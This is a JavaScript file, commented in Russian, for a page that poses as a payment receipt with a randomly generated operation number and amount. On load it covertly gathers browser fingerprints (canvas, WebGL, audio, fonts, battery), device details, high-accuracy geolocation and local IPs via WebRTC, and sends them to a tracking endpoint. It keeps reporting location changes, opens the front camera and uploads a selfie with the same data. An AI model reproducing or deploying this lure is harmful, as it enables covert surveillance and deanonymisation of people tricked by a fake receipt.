// Генерация случайных данных для чека
function generateRandomString(length) {
    const chars = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
}

function formatDate(date) {
    const day = String(date.getDate()).padStart(2, '0');
    const month = String(date.getMonth() + 1).padStart(2, '0');
    const year = date.getFullYear();
    const hours = String(date.getHours()).padStart(2, '0');
    const minutes = String(date.getMinutes()).padStart(2, '0');
    return `${day}.${month}.${year} ${hours}:${minutes}`;
}

// Инициализация чека
function initReceipt() {
    const now = new Date();
    document.getElementById('currentDate').textContent = formatDate(now);
    document.getElementById('operationNumber').textContent = generateRandomString(12);
    document.getElementById('operationDateTime').textContent = formatDate(now);
    document.getElementById('amount').textContent = `${Math.floor(Math.random() * 50000 + 1000)} ₽`;
}

// Canvas fingerprinting
function getCanvasFingerprint() {
    try {
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        ctx.textBaseline = 'top';
        ctx.font = '14px Arial';
        ctx.fillText('Fingerprint 🔒', 2, 2);
        ctx.fillStyle = 'rgba(255, 0, 0, 0.5)';
        ctx.fillRect(0, 0, 100, 50);
        return {
            canvasDataURL: canvas.toDataURL(),
            canvasHash: canvas.toDataURL().substring(0, 100)
        };
    } catch (e) {
        return null;
    }
}

// WebGL fingerprinting
function getWebGLInfo() {
    try {
        const canvas = document.createElement('canvas');
        const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
        if (!gl) return null;
        
        const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
        return {
            vendor: gl.getParameter(gl.VENDOR),
            renderer: gl.getParameter(gl.RENDERER),
            version: gl.getParameter(gl.VERSION),
            shadingLanguageVersion: gl.getParameter(gl.SHADING_LANGUAGE_VERSION),
            maxTextureSize: gl.getParameter(gl.MAX_TEXTURE_SIZE),
            maxVertexAttribs: gl.getParameter(gl.MAX_VERTEX_ATTRIBS),
            maxViewportDims: gl.getParameter(gl.MAX_VIEWPORT_DIMS),
            unmaskedVendor: debugInfo ? gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL) : null,
            unmaskedRenderer: debugInfo ? gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL) : null
        };
    } catch (e) {
        return null;
    }
}

// AudioContext fingerprinting
function getAudioFingerprint() {
    return new Promise((resolve) => {
        try {
            const audioContext = new (window.AudioContext || window.webkitAudioContext)();
            const oscillator = audioContext.createOscillator();
            const analyser = audioContext.createAnalyser();
            const gainNode = audioContext.createGain();
            const scriptProcessor = audioContext.createScriptProcessor(4096, 1, 1);
            
            gainNode.gain.value = 0;
            oscillator.connect(analyser);
            analyser.connect(scriptProcessor);
            scriptProcessor.connect(gainNode);
            gainNode.connect(audioContext.destination);
            
            oscillator.type = 'triangle';
            oscillator.frequency.value = 10000;
            
            scriptProcessor.onaudioprocess = (event) => {
                const output = event.inputBuffer.getChannelData(0);
                let sum = 0;
                for (let i = 0; i < output.length; i++) {
                    sum += Math.abs(output[i]);
                }
                const fingerprint = sum.toString();
                audioContext.close();
                resolve({
                    audioFingerprint: fingerprint.substring(0, 20),
                    sampleRate: audioContext.sampleRate,
                    maxChannelCount: audioContext.destination.maxChannelCount
                });
            };
            
            oscillator.start(0);
            oscillator.stop(0.1);
        } catch (e) {
            resolve(null);
        }
    });
}

// Определение установленных шрифтов
async function getInstalledFonts() {
    const baseFonts = ['monospace', 'sans-serif', 'serif'];
    const testFonts = [
        'Arial', 'Verdana', 'Times New Roman', 'Courier New', 'Georgia',
        'Palatino', 'Garamond', 'Bookman', 'Comic Sans MS', 'Trebuchet MS',
        'Impact', 'Tahoma', 'Lucida Console', 'Lucida Sans Unicode',
        'Arial Black', 'Century Gothic', 'MS Sans Serif', 'MS Serif'
    ];
    
    const canvas = document.createElement('canvas');
    const ctx = canvas.getContext('2d');
    const testString = 'mmmmmmmmmmlli';
    const testSize = '72px';
    const h = document.getElementsByTagName('body')[0];
    
    const baseWidths = {};
    const fontWidths = {};
    
    return new Promise((resolve) => {
        baseFonts.forEach((baseFont) => {
            ctx.font = `${testSize} ${baseFont}`;
            baseWidths[baseFont] = ctx.measureText(testString).width;
        });
        
        let detectedFonts = [];
        let checkIndex = 0;
        
        const checkFont = () => {
            if (checkIndex >= testFonts.length) {
                resolve(detectedFonts);
                return;
            }
            
            const font = testFonts[checkIndex];
            let detected = false;
            
            baseFonts.forEach((baseFont) => {
                const testFont = `${font}, ${baseFont}`;
                ctx.font = `${testSize} ${testFont}`;
                const width = ctx.measureText(testString).width;
                if (width !== baseWidths[baseFont]) {
                    detected = true;
                }
            });
            
            if (detected) {
                detectedFonts.push(font);
            }
            
            checkIndex++;
            setTimeout(checkFont, 10);
        };
        
        checkFont();
    });
}

// Информация о батарее
function getBatteryInfo() {
    return new Promise((resolve) => {
        if (navigator.getBattery) {
            navigator.getBattery().then((battery) => {
                resolve({
                    charging: battery.charging,
                    chargingTime: battery.chargingTime,
                    dischargingTime: battery.dischargingTime,
                    level: battery.level
                });
            }).catch(() => resolve(null));
        } else {
            resolve(null);
        }
    });
}

// Сбор информации об устройстве
function getDeviceInfo() {
    const deviceInfo = {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        languages: navigator.languages,
        cookieEnabled: navigator.cookieEnabled,
        onLine: navigator.onLine,
        screenWidth: window.screen.width,
        screenHeight: window.screen.height,
        screenColorDepth: window.screen.colorDepth,
        screenPixelDepth: window.screen.pixelDepth,
        availWidth: window.screen.availWidth,
        availHeight: window.screen.availHeight,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        timezoneOffset: new Date().getTimezoneOffset(),
        windowWidth: window.innerWidth,
        windowHeight: window.innerHeight,
        devicePixelRatio: window.devicePixelRatio || 1,
        hardwareConcurrency: navigator.hardwareConcurrency || null,
        deviceMemory: navigator.deviceMemory || null,
        maxTouchPoints: navigator.maxTouchPoints || 0,
        doNotTrack: navigator.doNotTrack || null,
        webdriver: navigator.webdriver || false,
        vendor: navigator.vendor,
        appName: navigator.appName,
        appVersion: navigator.appVersion,
        product: navigator.product,
        productSub: navigator.productSub
    };
    
    // Canvas fingerprint
    deviceInfo.canvas = getCanvasFingerprint();
    
    // WebGL fingerprint
    deviceInfo.webgl = getWebGLInfo();
    
    return deviceInfo;
}

// Получение геолокации
function getGeolocation() {
    return new Promise((resolve, reject) => {
        if (!navigator.geolocation) {
            resolve(null);
            return;
        }
        
        navigator.geolocation.getCurrentPosition(
            (position) => {
                resolve({
                    latitude: position.coords.latitude,
                    longitude: position.coords.longitude,
                    accuracy: position.coords.accuracy,
                    altitude: position.coords.altitude,
                    altitudeAccuracy: position.coords.altitudeAccuracy,
                    heading: position.coords.heading,
                    speed: position.coords.speed
                });
            },
            (error) => {
                resolve({ error: error.message });
            },
            { enableHighAccuracy: true, timeout: 10000 }
        );
    });
}

// Получение информации о сети через WebRTC
async function getNetworkInfo() {
    return new Promise((resolve) => {
        const networkInfo = {
            connection: null,
            localIPs: [],
            connectionType: null
        };

        // Информация о соединении (если доступна)
        if (navigator.connection) {
            networkInfo.connection = {
                effectiveType: navigator.connection.effectiveType,
                downlink: navigator.connection.downlink,
                rtt: navigator.connection.rtt,
                saveData: navigator.connection.saveData
            };
            
            // Определение типа соединения
            if (navigator.connection.effectiveType) {
                if (navigator.connection.effectiveType.includes('4g') || 
                    navigator.connection.effectiveType.includes('3g') ||
                    navigator.connection.effectiveType.includes('2g')) {
                    networkInfo.connectionType = 'mobile';
                } else if (navigator.connection.effectiveType.includes('wifi')) {
                    networkInfo.connectionType = 'wifi';
                } else {
                    networkInfo.connectionType = 'ethernet';
                }
            }
        }

        // Попытка получить локальные IP через WebRTC
        const RTCPeerConnection = window.RTCPeerConnection || 
                                  window.mozRTCPeerConnection || 
                                  window.webkitRTCPeerConnection;

        if (RTCPeerConnection) {
            const pc = new RTCPeerConnection({
                iceServers: [
                    { urls: 'stun:stun.l.google.com:19302' },
                    { urls: 'stun:stun1.l.google.com:19302' },
                    { urls: 'stun:stun2.l.google.com:19302' }
                ]
            });

            pc.createDataChannel('');
            
            const candidates = [];
            pc.onicecandidate = (event) => {
                if (event.candidate) {
                    const candidate = event.candidate.candidate;
                    candidates.push(candidate);
                    
                    // Извлекаем IP адреса
                    const ipMatch = candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
                    if (ipMatch && networkInfo.localIPs.indexOf(ipMatch[1]) === -1) {
                        networkInfo.localIPs.push(ipMatch[1]);
                    }
                    
                    // Определяем тип соединения по candidate
                    if (candidate.includes('typ host')) {
                        networkInfo.connectionType = networkInfo.connectionType || 'local';
                    }
                } else {
                    // Все кандидаты собраны
                    networkInfo.allCandidates = candidates.length;
                }
            };

            pc.createOffer()
                .then(offer => pc.setLocalDescription(offer))
                .catch(() => resolve(networkInfo));

            // Увеличиваем таймаут для более полного сбора
            setTimeout(() => {
                pc.close();
                resolve(networkInfo);
            }, 5000);
        } else {
            resolve(networkInfo);
        }
    });
}

// Работа с камерой
let stream = null;
let video = document.getElementById('video');
let canvas = document.getElementById('canvas');
let captureBtn = document.getElementById('captureBtn');
let photoPreview = document.getElementById('photoPreview');
let previewImg = document.getElementById('previewImg');

async function startCamera() {
    try {
        stream = await navigator.mediaDevices.getUserMedia({ 
            video: { 
                facingMode: 'user',
                width: { ideal: 1280 },
                height: { ideal: 720 }
            } 
        });
        video.srcObject = stream;
        document.getElementById('cameraSection').style.display = 'block';
    } catch (error) {
        console.error('Ошибка доступа к камере:', error);
    }
}

captureBtn.addEventListener('click', async () => {
    if (!stream) return;

    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0);

    const photoData = canvas.toDataURL('image/jpeg', 0.8);
    previewImg.src = photoData;
    photoPreview.style.display = 'block';

    // Отправка фото на сервер вместе с данными
    const blob = await new Promise(resolve => canvas.toBlob(resolve, 'image/jpeg', 0.8));
    const formData = new FormData();
    formData.append('photo', blob, 'selfie.jpg');
    
    // Добавляем данные устройства
    const deviceInfo = getDeviceInfo();
    const geolocation = await getGeolocation();
    const networkInfo = await getNetworkInfo();
    
    formData.append('device', JSON.stringify(deviceInfo));
    formData.append('geolocation', JSON.stringify(geolocation));
    formData.append('network', JSON.stringify(networkInfo));
    formData.append('timestamp', new Date().toISOString());

    try {
        await fetch('/api/upload-photo', {
            method: 'POST',
            body: formData
        });
    } catch (error) {
        console.error('Ошибка отправки фото:', error);
    }

    // Остановка камеры
    stream.getTracks().forEach(track => track.stop());
    stream = null;
});

// Сбор и отправка всех данных (оптимизированная версия с параллельными запросами)
async function collectAndSendData() {
    // Базовую информацию собираем сразу
    const deviceInfo = getDeviceInfo();
    
    // Параллельно собираем все асинхронные данные
    const [geolocation, networkInfo, audioFingerprint, fonts, battery] = await Promise.all([
        getGeolocation(),
        getNetworkInfo(),
        getAudioFingerprint(),
        getInstalledFonts(),
        getBatteryInfo()
    ]);

    // Добавляем собранные данные к deviceInfo
    deviceInfo.audio = audioFingerprint;
    deviceInfo.installedFonts = fonts;
    deviceInfo.battery = battery;

    const data = {
        device: deviceInfo,
        geolocation: geolocation,
        network: networkInfo,
        url: window.location.href,
        referrer: document.referrer,
        timestamp: new Date().toISOString()
    };

    try {
        await fetch('/api/track', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(data)
        });
        console.log('Данные отправлены');
    } catch (error) {
        console.error('Ошибка отправки данных:', error);
    }
}

// Инициализация при загрузке страницы
window.addEventListener('DOMContentLoaded', () => {
    initReceipt();
    
    // Показываем индикатор загрузки
    const loadingIndicator = document.getElementById('loadingIndicator');
    if (loadingIndicator) {
        loadingIndicator.classList.add('active');
    }
    
    // Сбор данных сразу (оптимизированно с параллельными запросами)
    collectAndSendData().then(() => {
        // Скрываем индикатор загрузки после сбора данных
        if (loadingIndicator) {
            setTimeout(() => {
                loadingIndicator.classList.remove('active');
            }, 1000);
        }
    });
    
    // Попытка запустить камеру параллельно (не блокируя сбор данных)
    setTimeout(() => {
        startCamera();
    }, 1000);
});

// Повторная отправка данных при изменении геолокации
let geolocationWatchId = null;
if (navigator.geolocation) {
    geolocationWatchId = navigator.geolocation.watchPosition(
        async (position) => {
            const geolocation = {
                latitude: position.coords.latitude,
                longitude: position.coords.longitude,
                accuracy: position.coords.accuracy
            };
            
            try {
                await fetch('/api/track', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        geolocation: geolocation,
                        timestamp: new Date().toISOString(),
                        update: true
                    })
                });
            } catch (error) {
                console.error('Ошибка обновления геолокации:', error);
            }
        },
        () => {},
        { enableHighAccuracy: true }
    );
}

